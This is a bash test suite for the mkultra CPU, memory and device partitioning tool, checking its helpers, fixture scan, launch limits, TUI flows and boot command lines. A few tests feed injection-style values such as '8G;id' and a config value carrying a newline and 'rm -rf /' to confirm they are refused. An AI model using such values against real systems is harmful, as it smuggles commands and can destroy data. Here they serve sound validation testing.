#!/usr/bin/env bash
# tests/run.sh - static + unit + fixture tests (no hardware, no root changes)
set -uo pipefail
T="$(cd "$(dirname "$0")" && pwd)"; ROOT="$(cd "${T}/.." && pwd)"
pass=0; fail=0
ok()  { pass=$((pass+1)); echo "  ok   $1"; }
bad() { fail=$((fail+1)); echo "  FAIL $1"; [ -n "${2:-}" ] && echo "       got: $2"; }
eq()  { [ "$2" = "$3" ] && ok "$1" || bad "$1 (want '$3')" "$2"; }

echo "== syntax"
while IFS= read -r f; do bash -n "${f}" 2>/dev/null && ok "bash -n ${f#${ROOT}/}" || bad "bash -n ${f#${ROOT}/}"; done \
    < <(cd "${ROOT}" && { ls install bin/mkultra; find . -name '*.sh' -not -path './.git/*'; } | sed "s|^\./||;s|^|${ROOT}/|")
if command -v shellcheck >/dev/null; then
    shellcheck -S error "${ROOT}/install" "${ROOT}/bin/mkultra" "${ROOT}"/lib/*.sh && ok shellcheck || bad shellcheck
else echo "  skip shellcheck (not installed)"; fi

W=$(mktemp -d); trap 'rm -rf "${W}"' EXIT
export MK_STATE="${W}/state" MK_ETC="${W}/etc" MK_LOG_DIR="${W}/log" MK_RUN="${W}/run" MKULTRA_CONF="${W}/etc/mkultra.conf"
. "${ROOT}/lib/common.sh"; . "${ROOT}/lib/detect.sh"; . "${ROOT}/lib/backend.sh"; . "${ROOT}/lib/bootloader.sh"

echo "== list / mask helpers"
eq "expand"          "$(mk_list_expand '0-3,8,10-11')" "0 1 2 3 8 10 11"
eq "compress"        "$(mk_list_compress '11 0 2 1 3 8 10')" "0-3,8,10-11"
eq "mask 0xF0"       "$(mk_mask_to_list 0xF0 16)" "4-7"
eq "mask >32 bits"   "$(mk_mask_to_list 0xFFFFFFFFFFF0 48)" "4-47"
eq "mask cap"        "$(mk_mask_to_list 0xFFFFFFF0 12)" "4-11"
echo "== sizes"
eq "16G bytes"  "$(mk_size_bytes 16G)" "17179869184"
eq "16GB gib"   "$(mk_size_gib 16GB)" "16"
eq "81917M kerf" "$(mk_size_kerf 81917M)" "81917MB"
eq "8G kerf"    "$(mk_size_kerf 8G)" "8GB"
echo "== partition naming"
eq "sdb"     "$(mk_part_path /dev/sdb 1)" "/dev/sdb1"
eq "nvme"    "$(mk_part_path /dev/nvme1n1 2)" "/dev/nvme1n1p2"
eq "mmc"     "$(mk_part_path /dev/mmcblk0 3)" "/dev/mmcblk0p3"
eq "pci short" "$(mk_pci_full 01:00.0)" "0000:01:00.0"
echo "== cmdline inheritance"
eq "strip" "$(mk_cmdline_strip 'BOOT_IMAGE=/v root=UUID=1 rw intel_iommu=on iommu=pt movablecore=9G mkultra.autolaunch=agent cryptdevice=UUID=x:root initrd=/i quiet')" "root=UUID=1 rw cryptdevice=UUID=x:root quiet"
echo "== config set/get roundtrip"
mkdir -p "${MK_ETC}"; : > "${MKULTRA_CONF}"; chmod 644 "${MKULTRA_CONF}"
mk_config_set CHILD_CMDLINE_EXTRA 'a="b" $HOME `x` \y' >/dev/null
eq "special chars" "$(mk_config_get CHILD_CMDLINE_EXTRA)" 'a="b" $HOME `x` \y'
mk_config_set CHILD_MEMORY 8G; mk_config_set CHILD_MEMORY 12G
eq "overwrite once" "$(grep -c '^CHILD_MEMORY=' "${MKULTRA_CONF}")" "1"
chmod 666 "${MKULTRA_CONF}"; ( mk_load_config ) >/dev/null 2>&1 && bad "world-writable config refused" || ok "world-writable config refused"; chmod 644 "${MKULTRA_CONF}"
echo "== legacy config mapping"
( CHILD_CPU_MASK=0xFFF0 CHILD_MEMORY_SIZE=81917M PASSTHROUGH_PCI_DEVICES="01:00.0 00:14.0"; CHILD_CPUS=""; CHILD_MEMORY=""; CHILD_DEVICES=""
  mk_legacy_config_map; echo "${CHILD_MEMORY}|${CHILD_DEVICES}" ) > "${W}/legacy"
eq "v1 keys mapped" "$(cat "${W}/legacy")" "81917M|0000:01:00.0 0000:00:14.0"

echo "== scanner on fixture machine"
bash "${T}/make-fixture.sh" "${W}/sysroot"
( export MK_SYSROOT="${W}/sysroot"; _R="${W}/sysroot"; mk_detect_all ) >/dev/null 2>&1
. "${MK_STATE}/detect.env"
eq "distro"      "${DET_DISTRO_FAMILY}/${DET_PKG}" "arch/pacman"
eq "bootloader"  "${DET_BOOTLOADER}" "systemd-boot"
eq "firmware"    "${DET_FIRMWARE}" "uefi"
eq "cpus"        "${DET_CPU_COUNT}" "16"
eq "hybrid"      "${DET_CPU_HYBRID}" "yes"
eq "phys mem"    "${DET_MEM_PHYS_GIB}" "64"
eq "iommu param" "${DET_IOMMU_PARAM}" "intel_iommu=on iommu=pt"
eq "base cmdline" "${DET_CMDLINE_BASE}" "root=UUID=1234 rw rootflags=subvol=@ cryptdevice=UUID=abcd:root quiet"
eq "mk kernel"   "${DET_MK_KERNELS}" "6.18.0-mkultra"
eq "host cpus (CPU0 + E-cores)" "${REC_HOST_CPUS}" "0,8-10"
eq "child cpus"  "${REC_CHILD_CPUS}" "1-7,11-15"
eq "child mem"   "${REC_CHILD_MEMORY}" "28G"
eq "movablecore" "${REC_MOVABLECORE}" "56G"
eq "smoke"       "${REC_SMOKE_CPUS}/${REC_SMOKE_MEMORY}" "1-2/4G"
eq "default nic" "${DET_NET_DEFAULT_IF}" "enp5s0"
eq "cpu-map lines" "$(wc -l < "${MK_STATE}/cpu-map")" "16"
echo "== APIC translation"
eq "logical->apic" "$(mk_cpus_physical 4-7)" "8,10,12,14"
eq "logical mode"  "$(KERF_CPU_IDS=logical mk_cpus_physical 4-7)" "4-7"
echo "== per-launch CPU / memory overrides: limits and validation"
export MK_CPU_ONLINE_FILE="${W}/sysroot/sys/devices/system/cpu/online"
printf 'Node 0, zone   Normal\n        present  1000\nNode 0, zone  Movable\n  pages free 5\n        present  4194304\n' > "${W}/zoneinfo16"
printf 'Node 0, zone   Normal\n        present  1000\nNode 0, zone  Movable\n        present  0\n' > "${W}/zoneinfo0"
eq "movable zone size" "$(MK_ZONEINFO="${W}/zoneinfo16" mk_movable_mib)" "16384"
eq "no movable zone" "$(MK_ZONEINFO="${W}/zoneinfo0" mk_movable_mib)" "0"
eq "known CPUs" "$(mk_list_compress "$(mk_cpus_known)")" "0-15"
eq "limits" "$(MK_ZONEINFO="${W}/zoneinfo16" MK_POOL_ENV=/nonexistent; DET_ZONE_MOVABLE_MIB=0; mk_launch_limits; echo "${LIM_CPUS}|${LIM_MEM_MAX_MIB}|${LIM_POOL_MEMORY}")" "1-15|16256|"
v() { ( export MK_ZONEINFO="${MK_ZONEINFO_T:-${W}/zoneinfo16}"; MK_POOL_ENV="${MK_POOL_ENV_T:-/nonexistent}"; DET_ZONE_MOVABLE_MIB=0; DET_MEM_TOTAL_MIB=64000; mk_launch_validate "$1" "$2" ) > "${W}/v.out" 2>&1; }
v 4-7 8G && ok "4-7 / 8G accepted" || bad "4-7 / 8G accepted" "$(cat "${W}/v.out")"
v 1-15 15G && ok "every CPU but 0, 15G accepted" || bad "1-15 / 15G" "$(cat "${W}/v.out")"
v 0-3 8G && bad "CPU 0 refused" || { grep -q 'CPU 0 stays with the host' "${W}/v.out" && ok "CPU 0 refused" || bad "CPU 0 message" "$(cat "${W}/v.out")"; }
v 4,16 8G && bad "unknown CPU refused" || { grep -q 'CPU 16 does not exist' "${W}/v.out" && ok "unknown CPU refused" || bad "unknown CPU message" "$(cat "${W}/v.out")"; }
v x-y 8G && bad "malformed CPU list refused" || ok "malformed CPU list refused"
v "" 8G && bad "empty CPU list refused" || ok "empty CPU list refused"
v 4-7 lots && bad "malformed size refused" || ok "malformed size refused"
v 4-7 256M && bad "tiny memory refused" || ok "tiny memory refused"
v 4-7 16G && bad "memory over the boot ceiling refused" || { grep -q 'at most 15G (16256M' "${W}/v.out" && grep -q 'MOVABLECORE' "${W}/v.out" && ok "memory over the boot ceiling refused, with the way out" || bad "ceiling message" "$(cat "${W}/v.out")"; }
MK_ZONEINFO_T="${W}/zoneinfo0" v 4-7 8G && grep -q 'no movable zone' "${W}/v.out" && ok "no movable zone: allowed with a warning" || bad "no zone warning" "$(cat "${W}/v.out")"
MK_ZONEINFO_T="${W}/zoneinfo0" v 4-7 100G && bad "no zone: more than the machine refused" || ok "no zone: more than the machine refused"
v 4-7,9-8 8G && bad "descending CPU range refused" || ok "descending CPU range refused"
eq "descending range is an error" "$(mk_list_expand 9-8 >/dev/null 2>&1; echo $?)" "1"
( export MK_ZONEINFO="${W}/zoneinfo0"; MK_POOL_ENV=/nonexistent; DET_ZONE_MOVABLE_MIB=65536; DET_MEM_TOTAL_MIB=64000; mk_launch_validate 4-7 8G ) > "${W}/v.out" 2>&1 \
    && grep -q 'no movable zone' "${W}/v.out" && ok "a scan from an earlier boot does not raise this boot's ceiling" || bad "stale scan ceiling" "$(cat "${W}/v.out")"
( export MK_ZONEINFO="${W}/no-such-zoneinfo"; MK_POOL_ENV=/nonexistent; DET_ZONE_MOVABLE_MIB=65536; DET_MEM_TOTAL_MIB=64000; mk_launch_limits; echo "${LIM_ZONE_KNOWN}/${LIM_MEM_MAX_MIB}" ) > "${W}/v.out" 2>&1
eq "unreadable zoneinfo: the scan's zone is not trusted (unknown)" "$(cat "${W}/v.out")" "0/0"
printf 'Node 0, zone  Movable\n        present  25600\n' > "${W}/zoneinfo100m"
MK_ZONEINFO_T="${W}/zoneinfo100m" v 4-7 1G && bad "known zone smaller than the headroom refuses (not 'unknown')" || { grep -q 'at most 0G' "${W}/v.out" && ok "known zone smaller than the headroom refuses (not 'unknown')" || bad "zero-capacity zone message" "$(cat "${W}/v.out")"; }
( export MK_ZONEINFO="${W}/zoneinfo16"; MK_POOL_ENV=/nonexistent; DET_ZONE_MOVABLE_MIB=0; CHILD_ROOT_MODE=ram; CHILD_RAMROOT_MIB=4000; mk_launch_validate 4-7 2G ) > "${W}/v.out" 2>&1 \
    && bad "in-memory root needs enough memory (validation)" || { grep -q 'in-memory root' "${W}/v.out" && ok "in-memory root needs enough memory (validation)" || bad "ram-root message" "$(cat "${W}/v.out")"; }
( export MK_ZONEINFO="${W}/zoneinfo16"; MK_POOL_ENV=/nonexistent; DET_ZONE_MOVABLE_MIB=0; CHILD_ROOT_MODE=ram; CHILD_RAMROOT_MIB=4000; mk_launch_validate 4-7 11G ) >/dev/null 2>&1 \
    && ok "in-memory root with enough memory accepted" || bad "in-memory root with enough memory accepted"
echo 'POOL_CPUS="4-7" POOL_PHYS="8,10,12,14" POOL_MEMORY="8G" POOL_DEVICES=""' > "${W}/pool.env.t"
MK_POOL_ENV_T="${W}/pool.env.t" MK_ZONEINFO_T="${W}/zoneinfo0" v 4-5 8G && ! grep -q 'no movable zone' "${W}/v.out" && ok "reserved pool proves the ceiling" || bad "pool as ceiling" "$(cat "${W}/v.out")"
MK_POOL_ENV_T="${W}/pool.env.t" MK_ZONEINFO_T="${W}/zoneinfo0" v 4-5 9G && bad "no zone: above the reserved pool refused" || ok "no zone: above the reserved pool refused"
MK_POOL_ENV_T="${W}/pool.env.t" v 4-5 12G && grep -q 'more than the pool reserved this boot' "${W}/v.out" && ok "larger than the reserved pool: warned" || bad "pool grow warning" "$(cat "${W}/v.out")"
MK_POOL_ENV_T="${W}/pool.env.t" v 2-5 4G && grep -q 'not all in the pool reserved' "${W}/v.out" && ok "CPUs outside the reserved pool: noted" || bad "pool cpu note" "$(cat "${W}/v.out")"
# the saved memory over the ceiling is tried (as a plain launch does); a value picked for this launch is refused
( export MK_ZONEINFO="${W}/zoneinfo16"; MK_POOL_ENV=/nonexistent; MK_ZONE_RECORD=/nonexistent; CHILD_MEMORY=20G; unset MK_LAUNCH_MEMORY; mk_launch_validate 4-5 20G ) > "${W}/v.out" 2>&1 \
    && grep -q 'saved CHILD_MEMORY=20G is more than the movable zone' "${W}/v.out" && ok "CPU-only override: saved memory over the ceiling is warned, not refused" || bad "saved memory admission" "$(cat "${W}/v.out")"
( export MK_ZONEINFO="${W}/zoneinfo16"; MK_POOL_ENV=/nonexistent; MK_ZONE_RECORD=/nonexistent; CHILD_MEMORY=20G; MK_LAUNCH_MEMORY=20G; mk_launch_validate 4-5 20G ) > "${W}/v.out" 2>&1 \
    && bad "memory picked for this launch over the ceiling is refused" || ok "memory picked for this launch over the ceiling is refused"
# the zone recorded before the first pool of this boot is the ceiling, whatever the live zone reads later
echo 16384 > "${W}/zone-mib.t"
eq "recorded pre-pool zone wins over the live reading" "$(MK_ZONEINFO="${W}/zoneinfo0" MK_ZONE_RECORD="${W}/zone-mib.t" MK_POOL_ENV="${W}/pool.env.t"; mk_launch_limits; echo "${LIM_ZONE_KNOWN}|${LIM_MOVABLE_MIB}|${LIM_MEM_MAX_MIB}")" "1|16384|16256"
eq "pool memory is not counted twice on top of the recorded zone" "$(MK_ZONEINFO="${W}/zoneinfo16" MK_ZONE_RECORD="${W}/zone-mib.t" MK_POOL_ENV="${W}/pool.env.t"; mk_launch_limits; echo "${LIM_MEM_MAX_MIB}")" "16256"
eq "CPU numbers beyond any machine are an error, not a long loop" "$(mk_list_expand 4-999999 >/dev/null 2>&1; echo $?)" "1"
eq "over-long CPU numbers are an error" "$(mk_list_expand 123456789012345678901 >/dev/null 2>&1; echo $?)" "1"
# several settings in one replacement of the config file
( MK_CONF="${W}/many.conf"; printf '# c\nCHILD_CPUS="1"\nOTHER="x y"\nCHILD_MEMORY="1G"\n' > "${MK_CONF}"
  mk_config_set_many CHILD_CPUS "4-7" CHILD_MEMORY '8G' CHILD_DEVICES 'a "b" $c' >/dev/null 2>&1
  echo "$(mk_config_get CHILD_CPUS)|$(mk_config_get CHILD_MEMORY)|$(mk_config_get CHILD_DEVICES)|$(mk_config_get OTHER)|$(grep -c . "${MK_CONF}")" ) > "${W}/v.out" 2>&1
eq "mk_config_set_many: all keys in one write, other lines kept" "$(cat "${W}/v.out")" '4-7|8G|a "b" $c|x y|5'
( MK_CONF="${W}/nodir/sub/many.conf"; mkdir -p "${W}/nodir"; : > "${W}/nodir/sub"; mk_config_set_many CHILD_CPUS 4 >/dev/null 2>&1 ) && bad "mk_config_set_many reports a failed write" || ok "mk_config_set_many reports a failed write"
# an explicitly empty CHILD_DEVICES is not refilled from a legacy line
( MK_CONF="${W}/legacy.conf"; printf 'CHILD_CPUS="4-7"\nCHILD_MEMORY="8G"\nPASSTHROUGH_PCI_DEVICES="0000:01:00.0"\nCHILD_DEVICES=""\n' > "${MK_CONF}"; CHILD_DEVICES=""; mk_load_config; echo "[${CHILD_DEVICES}]" ) > "${W}/v.out" 2>&1
eq "explicitly empty CHILD_DEVICES wins over a legacy passthrough line" "$(cat "${W}/v.out")" "[]"
( MK_CONF="${W}/legacy2.conf"; printf 'CHILD_CPUS="4-7"\nCHILD_MEMORY="8G"\nPASSTHROUGH_PCI_DEVICES="0000:01:00.0"\n' > "${MK_CONF}"; CHILD_DEVICES=""; mk_load_config; echo "[${CHILD_DEVICES}]" ) > "${W}/v.out" 2>&1
eq "a legacy passthrough line alone is still honoured" "$(cat "${W}/v.out")" "[0000:01:00.0]"
echo "== mkultra tui (fixture scan, plain dialogs from an answer file)"
. "${ROOT}/lib/ui.sh"; . "${ROOT}/lib/tui.sh"
( unset -f mk_launch_limits; DET_ZONE_MOVABLE_MIB=8320; POOL_HEADROOM_MB=128; tui_limits; echo "${LIM_CPUS}|${LIM_MEM_MAX_MIB}" ) > "${W}/tl"
eq "tui limits (scan fallback): every scanned CPU but CPU 0; movable zone minus pool overhead" "$(cat "${W}/tl")" "1-15|8192"
eq "tui limits: memory limit unknown without movablecore" "$( unset -f mk_launch_limits; DET_ZONE_MOVABLE_MIB=0; tui_limits; echo "${LIM_MEM_MAX_MIB:-0}")" "0"
eq "tui limits: mk_launch_limits wins when present" "$( mk_launch_limits() { LIM_CPUS=2-3; LIM_MEM_MAX_MIB=4096; }; tui_limits; echo "${LIM_CPUS}|${LIM_MEM_MAX_MIB}")" "2-3|4096"
( LIM_MEM_MAX_MIB=8192; tui_mem_check 8G ) >/dev/null && ok "tui memory: 8G fits an 8G limit" || bad "tui memory: 8G fits"
( LIM_MEM_MAX_MIB=8192; tui_mem_check 9G ) > "${W}/tm" && bad "tui memory: above the boot limit refused" || ok "tui memory: above the boot limit refused"
grep -q 'MOVABLECORE' "${W}/tm" && ok "tui memory: says how to get a larger limit" || bad "tui memory hint" "$(cat "${W}/tm")"
( LIM_MEM_MAX_MIB=0; tui_mem_check 64G ) >/dev/null && ok "tui memory: limit 0 means unknown" || bad "tui memory: limit 0"
( LIM_MEM_MAX_MIB=""; tui_mem_check 256M ) >/dev/null && bad "tui memory: tiny size refused" || ok "tui memory: tiny size refused"
( LIM_MEM_MAX_MIB=""; tui_mem_check '8G;id' ) >/dev/null && bad "tui memory: junk refused" || ok "tui memory: junk refused"
( LIM_MEM_MAX_MIB=""; tui_mem_check 6144M ) >/dev/null && ok "tui memory: MiB sizes accepted" || bad "tui memory: 6144M"
( LIM_CPUS=1-15; tui_cpu_items 4-7; echo "${#TUI_ITEMS[@]}|${TUI_ITEMS[2]}|${TUI_ITEMS[11]}|${TUI_ITEMS[1]}|${TUI_ITEMS[22]}" ) > "${W}/tc"
eq "tui CPU list: one entry per usable CPU, saved ones ticked" "$(cut -d'|' -f1-3 "${W}/tc")" "45|off|on"
grep -q '^.*|CPU 1  P-core 1, node 0|' "${W}/tc" && ok "tui CPU list: core type from the scan" || bad "tui CPU type" "$(cat "${W}/tc")"
grep -q 'CPU 8  E-core 8, node 0  (scan: better left to the host)' "${W}/tc" && ok "tui CPU list: marks CPUs the scan keeps for the host" || bad "tui CPU host hint" "$(cat "${W}/tc")"
( DET_GPUS="0000:01:00.0|nvidia|12||GPU One"$'\n'"0000:00:02.0|i915|2|boot-display|iGPU"; DET_NICS="0000:05:00.0|igc|none|default-network|NIC"
  DET_STORAGE_CONTROLLERS="0000:04:00.0|nvme|9|host-root-disk|Root NVMe"; DET_USB_CONTROLLERS=""
  tui_device_items "0000:01:00.0"; printf '%s\n' "${TUI_ITEMS[@]}" ) > "${W}/td"
eq "tui devices: host root disk controller never offered" "$(grep -c '0000:04:00.0' "${W}/td")" "0"
eq "tui devices: saved device ticked" "$(sed -n 3p "${W}/td")" "on"
grep -q 'host loses its boot-display' "${W}/td" && grep -q 'NIC \[igc\] (no IOMMU) - host loses its default-network' "${W}/td" && ok "tui devices: says what the host loses" || bad "tui device text" "$(cat "${W}/td")"
printf '#!/bin/sh\necho "$*" >> "%s"\necho "conf=${MKULTRA_CONF:-} dry=${MK_DRY_RUN:-0}" >> "%s"\necho "recorder: $*"\n' "${W}/tui.calls" "${W}/tui.env" > "${W}/tui-rec"; chmod 755 "${W}/tui-rec"; : > "${W}/tui.calls"
# menus take the item's tag or its number; checklists take numbers (CPU n is number n here)
printf '%s\n' 1 "" custom "4 5 6 7" 6G launch "" quit > "${W}/ans1"
( MK_UI=plain UI_FD=9 MK_TUI_MKULTRA="${W}/tui-rec" "${ROOT}/bin/mkultra" tui 9<"${W}/ans1" ) > "${W}/tui1.out" 2>&1 && ok "tui: scripted session ends cleanly" || bad "tui scripted session" "$(tail -5 "${W}/tui1.out")"
eq "tui: status, then a custom launch" "$(cat "${W}/tui.calls" | tr '\n' '~')" "status~launch --cpus 4-7 --memory 6G --no-devices~"
grep -q 'Launch (custom): done' "${W}/tui1.out" && ok "tui: reports the result of an action" || bad "tui result line" "$(tail -5 "${W}/tui1.out")"
printf '%s\n' custom "2 3" 4G saved y "" back quit > "${W}/ans2"; : > "${W}/tui.calls"
( MK_UI=plain UI_FD=9 MK_TUI_MKULTRA="${W}/tui-rec" "${ROOT}/bin/mkultra" tui 9<"${W}/ans2" ) > "${W}/tui2.out" 2>&1
eq "tui: custom choice saved as the default" "$(mk_config_get CHILD_CPUS)|$(mk_config_get CHILD_MEMORY)|$(mk_config_get CHILD_DEVICES)" "2-3|4G|"
eq "tui: saving launches nothing" "$(wc -l < "${W}/tui.calls")" "0"
# presets: stand-ins for lib/presets.sh (the real one replaces them when present)
tui_stub=0
if ! declare -F mk_preset_save >/dev/null; then
tui_stub=1
mk_preset_names() { local f; for f in "${MK_ETC}"/presets.d/*.conf; do [ -f "${f}" ] && basename "${f}" .conf; done; return 0; }
mk_preset_load() { [ -f "${MK_ETC}/presets.d/$1.conf" ] || return 1; PRESET_CPUS="$(sed -n 1p "${MK_ETC}/presets.d/$1.conf")"; PRESET_MEMORY="$(sed -n 2p "${MK_ETC}/presets.d/$1.conf")"; PRESET_DEVICES_SET=0; }
mk_preset_save() { mkdir -p "${MK_ETC}/presets.d"; printf '%s\n' "$2" "$3" > "${MK_ETC}/presets.d/$1.conf"; }
mk_preset_delete() { rm -f "${MK_ETC}/presets.d/$1.conf"; }
export -f mk_preset_names mk_preset_load mk_preset_save mk_preset_delete
fi
printf '%s\n' custom "2 3" 4G preset 'bad name' "" lab "lab box" "" back presets lab launch "" quit > "${W}/ans4"; : > "${W}/tui.calls"
( MK_UI=plain UI_FD=9 MK_TUI_MKULTRA="${W}/tui-rec" "${ROOT}/bin/mkultra" tui 9<"${W}/ans4" ) > "${W}/tui4.out" 2>&1
grep -q "'bad name' is not a valid name" "${W}/tui4.out" && ok "tui: bad preset name refused" || bad "tui bad preset name" "$(tail -20 "${W}/tui4.out")"
eq "tui: custom choice saved as a preset, then launched from the presets menu" "$(cat "${W}/tui.calls" | tr '\n' '~')" "launch --preset lab~"
[ "${tui_stub}" = 1 ] && unset -f mk_preset_names mk_preset_load mk_preset_save mk_preset_delete; rm -rf "${MK_ETC}/presets.d"
echo "== mkultra tui: review fixes"
# plain prompts at a real terminal: answers are read even though $(...) captures stdout
if command -v script >/dev/null; then
    : > "${W}/tui.calls"
    printf 'launch\ny\n\nquit\n' | MK_TUI_MKULTRA="${W}/tui-rec" timeout 20 script -qec "${ROOT}/bin/mkultra tui --plain" /dev/null > "${W}/tui5.out" 2>&1
    eq "tui --plain at a terminal: the person's choices run (not the first item forever)" "$(cat "${W}/tui.calls" | tr '\n' '~')" "launch~"
else echo "  skip tui terminal test (no 'script')"; fi
# a lost answer stream never confirms
printf '%s\n' launch > "${W}/ans6"; : > "${W}/tui.calls"
( MK_UI=plain UI_FD=9 MK_TUI_MKULTRA="${W}/tui-rec" "${ROOT}/bin/mkultra" tui 9<"${W}/ans6" ) >/dev/null 2>&1
eq "tui: an answer stream that ends at a question means no" "$(wc -l < "${W}/tui.calls")" "0"
# --conf and --dry-run reach the commands the menu runs; no saves in dry-run
cp -p "${MKULTRA_CONF}" "${W}/alt.conf"; : > "${W}/tui.calls"; : > "${W}/tui.env"
printf '%s\n' launch y "" custom "2" 4G saved y "" back quit > "${W}/ans7"
( unset MKULTRA_CONF; MK_UI=plain UI_FD=9 MK_TUI_MKULTRA="${W}/tui-rec" "${ROOT}/bin/mkultra" --conf "${W}/alt.conf" --dry-run tui 9<"${W}/ans7" ) > "${W}/tui7.out" 2>&1
eq "tui: --conf and --dry-run passed on to actions" "$(cat "${W}/tui.env")" "conf=${W}/alt.conf dry=1"
cmp -s "${MKULTRA_CONF}" "${W}/alt.conf" && grep -q -- '--dry-run: nothing was saved' "${W}/tui7.out" && ok "tui: --dry-run saves nothing" || bad "tui dry-run save" "$(tail -5 "${W}/tui7.out")"
# stop names the instances that were shown
: > "${W}/tui.calls"
( MK_TUI_MKULTRA="${W}/tui-rec"; MK_UI=plain; ui_yesno() { return 0; }; ui_pause() { :; }; UI_LOG=/dev/null; tui_stop "agent" ) >/dev/null 2>&1
eq "tui: stop names the shown instance, never --all" "$(cat "${W}/tui.calls")" "stop agent"
# saved launch: settings changed while the question was open -> nothing launched
: > "${W}/tui.calls"; cp -p "${MKULTRA_CONF}" "${W}/conf.bak"
( MK_TUI_MKULTRA="${W}/tui-rec"; MK_UI=plain; UI_LOG=/dev/null; ui_pause() { :; }; ui_msg() { echo "MSG $2"; }
  mk_load_config; ui_yesno() { mk_config_set CHILD_MEMORY 1T >/dev/null; return 0; }; tui_launch_saved ) > "${W}/tui8.out" 2>&1
eq "tui: saved launch refuses settings that changed after confirming" "$(wc -l < "${W}/tui.calls")" "0"
cp -p "${W}/conf.bak" "${MKULTRA_CONF}"
( MK_TUI_MKULTRA="${W}/tui-rec"; MK_UI=plain; UI_LOG=/dev/null; ui_pause() { :; }; mk_load_config; ui_yesno() { return 0; }; tui_launch_saved ) >/dev/null 2>&1
eq "tui: saved launch runs when nothing changed" "$(cat "${W}/tui.calls")" "launch"
# profile saved as one write; a legacy device list does not come back
printf 'CHILD_CPUS="4-7"\nCHILD_MEMORY="8G"\nPASSTHROUGH_PCI_DEVICES="01:00.0"\n' > "${W}/leg.conf"; chmod 644 "${W}/leg.conf"
( MK_CONF="${W}/leg.conf"; tui_config_commit 2-3 4G "" ) && ok "tui: profile committed" || bad "tui profile commit"
eq "tui: emptied devices stay empty with a legacy config" "$( MK_CONF="${W}/leg.conf"; CHILD_DEVICES=""; PASSTHROUGH_PCI_DEVICES=""; mk_load_config "${W}/leg.conf"; echo "${CHILD_CPUS}|${CHILD_MEMORY}|${CHILD_DEVICES}")" "2-3|4G|"
eq "tui: no temp files left beside the config" "$(ls "${W}" | grep -c 'leg.conf.')" "0"
( MK_CONF="${W}/leg.conf"; tui_config_commit 2-3 $'4G\nrm -rf /' "" ) && bad "tui: bad value refused, file unchanged" || eq "tui: bad value refused, file unchanged" "$(grep -c rm "${W}/leg.conf")" "0"
( "${ROOT}/bin/mkultra" tui </dev/null ) > "${W}/tui3.out" 2>&1 && bad "tui without a terminal refused" || ok "tui without a terminal refused"
grep -q 'needs a terminal' "${W}/tui3.out" && ok "tui: explains why" || bad "tui no-terminal message" "$(cat "${W}/tui3.out")"
grep -q 'mkultra tui' <<< "$("${ROOT}/bin/mkultra" help)" && ok "help lists tui" || bad "help lists tui"
echo "== boot entry command lines"
DET_CMDLINE_BASE="root=UUID=1 rw"; DET_IOMMU_PARAM="amd_iommu=on iommu=pt"; MOVABLECORE=24G; MODULE_SIGNING_ENFORCE=false
eq "host entry"  "$(mk_boot_cmdline_host)" "root=UUID=1 rw amd_iommu=on iommu=pt movablecore=24G"
eq "agent entry" "$(mk_boot_cmdline_agent)" "root=UUID=1 rw amd_iommu=on iommu=pt movablecore=24G mkultra.autolaunch=agent"
CHILD_ROOT_PARTUUID=aa-bb; CHILD_CMDLINE_EXTRA=""
CHILD_ROOT_FS=btrfs; CHILD_ROOT_DEVICE=""; CHILD_LOCKDOWN=none
    eq "child cmdline" "$(mk_child_cmdline)" "root=PARTUUID=aa-bb rootfstype=btrfs rw rootwait console=mktty0 rd.luks=0 luks=0 rd.lvm=0 rd.md=0 mkultra.lockdown=off"
    CHILD_ROOT_FS=ext4
echo "== confirmation guards"
( MK_CONFIRM_TOKEN=WIPE-sdb mk_confirm_typed WIPE-sdb x </dev/null ) >/dev/null 2>&1 && ok "token matches" || bad "token matches"
( MK_CONFIRM_TOKEN=WIPE-sdb mk_confirm_typed WIPE-sdc x </dev/null ) >/dev/null 2>&1 && bad "token for other disk refused" || ok "token for other disk refused"
( mk_confirm "q" n </dev/null ) && bad "non-tty default no" || ok "non-tty default no"

echo "== kernel-pin edit"
cp "${ROOT}/lib/common.sh" "${W}/common.bak"
sed "s|^\(    : \"\${KERNEL_PINNED_COMMIT:=\)[0-9a-f]*\(}\"\)|\1deadbeef\2|" "${ROOT}/lib/common.sh" | grep -c 'KERNEL_PINNED_COMMIT:=deadbeef}' >/dev/null && ok "pin sed pattern" || bad "pin sed pattern"

echo "== mkultra CLI"
"${ROOT}/bin/mkultra" version | grep -q '^mkultra 2' && ok "version" || bad "version"
grep -q 'smoke-test' <<< "$("${ROOT}/bin/mkultra" help)" && ok "help" || bad "help"
"${ROOT}/bin/mkultra" bogus >/dev/null 2>&1 && bad "unknown command fails" || ok "unknown command fails"

echo "== units"
grep -lE '^(After|Requires)=.*\.service' "${ROOT}"/child/units/*.path "${ROOT}"/child/units/*.timer && bad "child: a path or timer waits for a service (ordering cycle at boot)" || ok "child: paths and timers wait for no service"
for u in "${ROOT}"/systemd/*.service "${ROOT}"/systemd/*.timer; do
    grep -q '^\[Unit\]' "${u}" && ok "$(basename "${u}")" || bad "$(basename "${u}")"
done
grep -q 'ConditionKernelCommandLine=mkultra.autolaunch' "${ROOT}/systemd/mkultra-launch.service" && ok "launch gated on boot entry" || bad "launch gated"

echo "== initramfs packing (python fallback) + AMD/Kali detection"
mkdir -p "${W}/tree/bin" "${W}/tree/lib/mkmods"; echo hi > "${W}/tree/init"; ln -s busybox "${W}/tree/bin/sh"
( mk_have(){ [ "$1" = python3 ]; }; mk_pack_initrd "${W}/tree" "${W}/t.img" ) && ok "python packer ran" || bad "python packer"
python3 - "${W}/t.img" <<'PY' && ok "cpio newc readable: init, bin/sh symlink, trailer" || bad "cpio content"
import gzip,sys
d=gzip.open(sys.argv[1]).read(); names=[]; i=0
while True:
    assert d[i:i+6]==b"070701"; ns=int(d[i+94:i+102],16); fs=int(d[i+54:i+62],16)
    n=d[i+110:i+110+ns-1].decode(); names.append(n)
    i=i+110+ns; i+=(4-i%4)%4; i+=fs; i+=(4-i%4)%4
    if n=="TRAILER!!!": break
assert "init" in names and "bin/sh" in names, names
PY
sed -i 's/^ID=arch/ID=kali\nID_LIKE=debian\nVERSION_CODENAME=kali-rolling/; s/GenuineIntel/AuthenticAMD/' "${W}/sysroot/etc/os-release" "${W}/sysroot/proc/cpuinfo"
( export MK_SYSROOT="${W}/sysroot"; _R="${W}/sysroot"; mk_detect_all ) >/dev/null 2>&1
. "${MK_STATE}/detect.env"
eq "kali family"   "${DET_DISTRO_ID}/${DET_DISTRO_FAMILY}/${DET_PKG}/${DET_DISTRO_CODENAME}" "kali/debian/apt/kali-rolling"
eq "amd iommu"     "${DET_IOMMU_PARAM}" "iommu=pt"
